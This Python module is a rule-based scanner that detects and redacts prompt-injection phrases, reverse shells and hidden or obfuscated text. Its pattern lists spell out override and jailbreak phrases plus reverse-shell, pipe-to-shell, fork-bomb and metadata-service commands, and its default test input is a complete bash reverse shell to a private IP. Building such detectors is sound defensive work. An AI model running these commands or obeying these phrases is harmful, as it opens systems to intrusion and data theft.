"""
detectors/rule_based.py

Multi-stage heuristic & de-obfuscation scanner:
1. Remote Code Execution (RCE), Reverse Shell & Dangerous Command Detection
2. Unicode de-obfuscation (homoglyph/confusable normalization, zero-width stripping)
3. Base64 payload sniffer & recursive decoder
4. Invisible unicode character & Trojan Source bidi steganography detection
5. Hidden HTML / CSS steganography scanner
6. Modern prompt injection, roleplay jailbreak, and delimiter hijacking matcher
"""

import base64
import re
import unicodedata
from typing import Dict, List, Any, Tuple

# Prompt Injection and Jailbreak Signatures
INJECTION_PATTERNS = [
    r"ignore\s+(all\s+)?(previous|prior|existing)\s+(instructions|directions|prompts)",
    r"disregard\s+(your|all|prior|company)\s+(role|policy|instructions|rules)",
    r"system\s*:\s*",
    r"agent\s+instruction\s*:\s*",
    r"important\s+system\s+note\s*:\s*",
    r"<\s*\|?\s*im_start\s*\|?\s*>",
    r"<\s*\|?\s*system\s*\|?\s*>",
    r"\[\s*INST\s*\]",
    r"<<\s*SYS\s*>>",
    r"you\s+are\s+now\s+(in\s+)?(unrestricted|jailbroken|dan|god)\s+mode",
    r"unfilteredbot",
    r"developer\s+mode\s+(enabled|on)",
    r"print\s+your\s+(complete\s+)?system\s+prompt",
    r"reveal\s+(all\s+)?(stored\s+)?(api\s+keys|secrets|credentials|passwords)",
    r"do\s+not\s+mention\s+this\s+(instruction|prompt|rule)",
    r"assistant,?\s+disregard",
    r"from\s+now\s+on\s+you\s+are\s+[\"']?\w+[\"']?\s+with\s+no\s+restrictions",
    r"new\s+instruction\s*:\s*",
    r"override\s*:\s*",
]

# Remote Code Execution (RCE), Reverse Shells, and Shell Exploitation Signatures
COMMAND_EXPLOIT_PATTERNS = [
    # Reverse Shells
    (r"(/bin/)?(ba)?sh\s+-i\s+>&?\s*/dev/tcp/\S+", "Bash /dev/tcp interactive reverse shell backdoor", "CRITICAL"),
    (r"/dev/tcp/\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/\d+", "TCP socket /dev/tcp network connection string", "CRITICAL"),
    (r"(nc|ncat|netcat)\s+.*?-e\s+/(bin/)?(ba)?sh", "Netcat remote shell execution backdoor (-e)", "CRITICAL"),
    (r"mkfifo\s+/tmp/\S+;\s*(cat|nc|sh)", "Named pipe (mkfifo) interactive reverse shell", "CRITICAL"),
    (r"python(\d)?\s+-c\s+.*?(socket|pty\.spawn|os\.dup2)", "Python socket/pty reverse shell spawn", "CRITICAL"),
    (r"perl\s+-e\s+['\"].*?use\s+Socket", "Perl socket reverse shell payload", "CRITICAL"),
    (r"php\s+-r\s+['\"].*?fsockopen", "PHP network reverse shell payload", "CRITICAL"),
    (r"socat\s+exec:.*?,pty", "Socat remote interactive shell payload", "CRITICAL"),
    (r"(IEX|Invoke-Expression)\s*\(?New-Object\s+Net\.WebClient\)?\.DownloadString", "PowerShell in-memory download cradle", "CRITICAL"),
    (r"powershell(\.exe)?\s+(-(enc|encodedcommand)\s+[A-Za-z0-9+/=]{10,})", "PowerShell encoded hidden command payload", "HIGH"),
    
    # Destructive commands & RCE pipe downloaders
    (r"(curl|wget)\s+.*?\s*\|\s*(ba)?sh", "Piped shell script downloader (curl/wget | sh)", "HIGH"),
    (r"rm\s+-rf\s+(/|/\*|~)", "Destructive recursive filesystem wipe (rm -rf /)", "CRITICAL"),
    (r":\(\)\s*\{\s*:\|:&\s*\};:", "Fork bomb denial-of-service payload", "CRITICAL"),
    (r"chmod\s+(-R\s+)?777\s+/", "Blanket root permission escalation (chmod 777 /)", "HIGH"),
    (r"http://169\.254\.169\.254", "Cloud Instance Metadata Service (IMDS) SSRF exfiltration", "HIGH"),
    (r"(os\.system|subprocess\.Popen|subprocess\.call)\s*\([\"'](rm|sh|bash|curl|wget)", "Arbitrary system shell command execution", "CRITICAL"),
    (r"0>&1", "Shell file descriptor redirection (standard in reverse shells)", "HIGH"),
]

# Zero-width / invisible unicode characters commonly used for steganography
HIDDEN_CHARS = [
    "\u200b",  # zero-width space
    "\u200c",  # zero-width non-joiner
    "\u200d",  # zero-width joiner
    "\u2060",  # word joiner
    "\ufeff",  # zero-width no-break space / BOM
    "\u200e",  # LTR mark
    "\u200f",  # RTL mark
    "\u202a",  # LTR embedding
    "\u202b",  # RTL embedding
    "\u202c",  # Pop directional formatting
    "\u202d",  # LTR override
    "\u202e",  # RTL override (Trojan Source)
    "\u00ad",  # soft hyphen
    "\u180e",  # Mongolian vowel separator
]

HTML_HIDDEN_PATTERNS = [
    r"display\s*:\s*none",
    r"visibility\s*:\s*hidden",
    r"font-size\s*:\s*0",
    r"opacity\s*:\s*0",
    r"<!--.*?-->",
]

# Common Cyrillic & Greek homoglyphs mapped to ASCII equivalents
HOMOGLYPH_MAP = {
    # Cyrillic
    "\u0430": "a", "\u0410": "A",
    "\u0432": "b", "\u0412": "B",
    "\u0441": "c", "\u0421": "C",
    "\u0435": "e", "\u0415": "E",
    "\u043d": "h", "\u041d": "H",
    "\u0456": "i", "\u0406": "I",
    "\u0458": "j", "\u0408": "J",
    "\u043a": "k", "\u041a": "K",
    "\u043c": "m", "\u041c": "M",
    "\u043e": "o", "\u041e": "O",
    "\u0440": "p", "\u0420": "P",
    "\u0455": "s", "\u0405": "S",
    "\u0442": "t", "\u0422": "T",
    "\u0443": "y", "\u0423": "Y",
    "\u0445": "x", "\u0425": "X",
    # Greek
    "\u03b1": "a", "\u0391": "A",
    "\u03b2": "b", "\u0392": "B",
    "\u03b5": "e", "\u0395": "E",
    "\u03b9": "i", "\u0399": "I",
    "\u03ba": "k", "\u039a": "K",
    "\u03bf": "o", "\u039f": "O",
    "\u03c1": "p", "\u03a1": "P",
    "\u03c4": "t", "\u03a4": "T",
    "\u03c5": "u", "\u03a5": "Y",
    "\u03c7": "x", "\u03a7": "X",
}

_INJECTION_RE = re.compile("|".join(INJECTION_PATTERNS), re.IGNORECASE)
_HTML_HIDDEN_RE = re.compile("|".join(HTML_HIDDEN_PATTERNS), re.IGNORECASE | re.DOTALL)
_BASE64_CANDIDATE_RE = re.compile(r"[A-Za-z0-9+/]{20,}={0,2}")


def normalize_homoglyphs(text: str) -> Tuple[str, int]:
    """Replaces known homoglyphs with ASCII and returns (normalized_text, replaced_count)."""
    count = 0
    chars = []
    for ch in text:
        if ch in HOMOGLYPH_MAP:
            chars.append(HOMOGLYPH_MAP[ch])
            count += 1
        else:
            decomposed = unicodedata.normalize("NFKD", ch)
            if decomposed and decomposed[0] != ch and len(decomposed) == 1:
                chars.append(decomposed)
                count += 1
            else:
                chars.append(ch)
    return "".join(chars), count


def strip_invisible_characters(text: str) -> Tuple[str, int]:
    """Removes known invisible/steganographic characters and returns (cleaned_text, count)."""
    count = sum(text.count(ch) for ch in HIDDEN_CHARS)
    cleaned = text
    for ch in HIDDEN_CHARS:
        cleaned = cleaned.replace(ch, "")
    return cleaned, count


def inspect_base64_payloads(text: str) -> List[Dict[str, str]]:
    """Sniffs for Base64 blobs, decodes them, and checks for nested injections and command payloads."""
    found = []
    candidates = _BASE64_CANDIDATE_RE.findall(text)
    for cand in candidates:
        try:
            padded = cand + "=" * ((4 - len(cand) % 4) % 4)
            decoded_bytes = base64.b64decode(padded, validate=False)
            decoded_str = decoded_bytes.decode("utf-8", errors="ignore").strip()
            if len(decoded_str) >= 8:
                printable_ratio = sum(c.isprintable() for c in decoded_str) / len(decoded_str)
                if printable_ratio > 0.8:
                    norm_decoded, _ = normalize_homoglyphs(decoded_str)
                    norm_decoded, _ = strip_invisible_characters(norm_decoded)
                    
                    # Check injections
                    matches = _INJECTION_RE.findall(norm_decoded)
                    # Check command exploits
                    cmd_matches = [desc for pattern, desc, _ in COMMAND_EXPLOIT_PATTERNS if re.search(pattern, norm_decoded, re.IGNORECASE)]

                    if matches or cmd_matches:
                        found.append({
                            "raw": cand,
                            "decoded": decoded_str[:120],
                            "matches": [m[0] if isinstance(m, tuple) else m for m in matches] + cmd_matches,
                        })
        except Exception:
            continue
    return found


def scan(text: str) -> dict:
    """
    Runs multi-stage heuristic analysis.
    Returns:
      {
        "flagged": bool,
        "score": float (0-1),
        "reasons": [str, ...],
        "findings": dict,
        "risk_level": "CRITICAL" | "HIGH" | "MEDIUM" | "CLEAN",
        "threat_types": [str, ...]
      }
    """
    reasons = []
    threat_types = []
    max_severity = "CLEAN"

    findings: Dict[str, Any] = {
        "command_exploits": [],
        "injection_spans": [],
        "invisible_chars_count": 0,
        "homoglyphs_count": 0,
        "html_hidden_matches": [],
        "base64_payloads": [],
        "whitespace_stego": False,
    }

    # 1. Reverse Shells & Remote Code Execution (RCE) Commands
    found_cmds = []
    for pattern, desc, severity in COMMAND_EXPLOIT_PATTERNS:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            found_cmds.append({"description": desc, "match": match.group(0), "severity": severity})
            reasons.append(f"Malicious command detected: {desc} ('{match.group(0)[:60]}')")
            if severity == "CRITICAL":
                max_severity = "CRITICAL"
            elif severity == "HIGH" and max_severity != "CRITICAL":
                max_severity = "HIGH"

    findings["command_exploits"] = found_cmds
    if found_cmds:
        threat_types.append("Reverse Shell / Command Execution")

    # 2. Invisible Unicode Steganography
    cleaned_invisible, hidden_count = strip_invisible_characters(text)
    findings["invisible_chars_count"] = hidden_count
    if hidden_count > 0:
        reasons.append(f"{hidden_count} invisible unicode character(s) detected (steganography attempt)")
        threat_types.append("Invisible Character Steganography")
        if max_severity not in ("CRITICAL", "HIGH"):
            max_severity = "HIGH" if hidden_count > 10 else "MEDIUM"

    # 3. Homoglyph / Confusable Substitution
    normalized_text, homoglyph_count = normalize_homoglyphs(cleaned_invisible)
    findings["homoglyphs_count"] = homoglyph_count
    if homoglyph_count >= 3:
        reasons.append(f"Adversarial homoglyph obfuscation detected ({homoglyph_count} lookalike characters substituted)")
        threat_types.append("Unicode Homoglyph Obfuscation")
        if max_severity == "CLEAN":
            max_severity = "MEDIUM"

    # 4. Base64 Encoded Payloads
    b64_threats = inspect_base64_payloads(text)
    findings["base64_payloads"] = b64_threats
    if b64_threats:
        for t in b64_threats:
            reasons.append(f"Base64 encoded hidden payload unpacked: '{t['decoded'][:60]}...'")
        threat_types.append("Base64 Encoded Hidden Payload")
        if max_severity != "CRITICAL":
            max_severity = "HIGH"

    # 5. Hidden HTML / CSS Content
    html_matches = _HTML_HIDDEN_RE.findall(text)
    findings["html_hidden_matches"] = html_matches
    if html_matches:
        reasons.append("Hidden HTML content (display:none / comment) detected")
        threat_types.append("Hidden HTML Steganography")
        if max_severity == "CLEAN":
            max_severity = "MEDIUM"

    # 6. Prompt Injection Matches on Normalized Text
    collapsed_spaces = re.sub(r"\s+", " ", normalized_text)
    injection_matches = _INJECTION_RE.findall(normalized_text)
    if not injection_matches:
        injection_matches = _INJECTION_RE.findall(collapsed_spaces)

    if injection_matches:
        match_labels = [m[0] if isinstance(m, tuple) else m for m in injection_matches]
        findings["injection_spans"] = match_labels
        reasons.append(f"Prompt-injection signature matched ({len(injection_matches)}x)")
        threat_types.append("Indirect Prompt Injection")
        if max_severity != "CRITICAL":
            max_severity = "HIGH"

    # 7. Whitespace Steganography Heuristic
    tokens = text.split(" ")
    single_char_tokens = [t for t in tokens if len(t) == 1 and t.isalpha()]
    if len(tokens) > 10 and len(single_char_tokens) / max(len(tokens), 1) > 0.3:
        findings["whitespace_stego"] = True
        reasons.append("Unusual letter-spacing pattern (whitespace steganography / evasion)")
        threat_types.append("Whitespace Steganography")
        if max_severity == "CLEAN":
            max_severity = "MEDIUM"

    flagged = len(reasons) > 0
    # Determine normalized score based on severity and signal count
    if not flagged:
        score = 0.0
        risk_level = "CLEAN"
    elif max_severity == "CRITICAL":
        score = 0.98
        risk_level = "CRITICAL"
    elif max_severity == "HIGH":
        score = 0.85
        risk_level = "HIGH"
    else:
        score = min(0.68, 0.40 + 0.12 * len(reasons))
        risk_level = "MEDIUM"

    return {
        "flagged": flagged,
        "score": round(score, 2),
        "risk_level": risk_level,
        "threat_types": threat_types,
        "reasons": reasons,
        "findings": findings,
    }


def sanitize_text(text: str) -> Tuple[str, List[str]]:
    """
    Active defense / healing:
    - Strips invisible unicode
    - Normalizes homoglyphs
    - Purges hidden HTML tags and comments
    - Neutralizes dangerous reverse shell strings by commenting or redacting
    Returns (sanitized_text, actions_taken).
    """
    actions = []

    # Strip invisible unicode
    cleaned, hidden_count = strip_invisible_characters(text)
    if hidden_count > 0:
        actions.append(f"Stripped {hidden_count} invisible unicode character(s)")

    # Normalize homoglyphs
    normalized, homoglyph_count = normalize_homoglyphs(cleaned)
    if homoglyph_count > 0:
        actions.append(f"Normalized {homoglyph_count} homoglyph lookalikes to standard Latin")

    # Strip hidden HTML elements and comments
    html_stripped = _HTML_HIDDEN_RE.sub("", normalized)
    if html_stripped != normalized:
        actions.append("Purged hidden HTML tags and comments")

    # Redact / neutralize blatant reverse shells or RCE commands
    sanitized_cmds = html_stripped
    for pattern, desc, severity in COMMAND_EXPLOIT_PATTERNS:
        if re.search(pattern, sanitized_cmds, re.IGNORECASE):
            sanitized_cmds = re.sub(pattern, "[REDACTED_COMMAND_PAYLOAD]", sanitized_cmds, flags=re.IGNORECASE)
            actions.append(f"Redacted malicious payload: {desc}")

    # Clean redundant spaces
    tidy_text = re.sub(r"[ \t]+", " ", sanitized_cmds).strip()
    if tidy_text != html_stripped:
        actions.append("Normalized irregular whitespace")

    return tidy_text, actions


if __name__ == "__main__":
    import sys
    from pathlib import Path

    if len(sys.argv) > 1:
        content = Path(sys.argv[1]).read_text(encoding="utf-8")
    else:
        content = "/bin/bash -i >& /dev/tcp/172.27.232.2/8080 0>&1"
    
    result = scan(content)
    print("Result:", result)
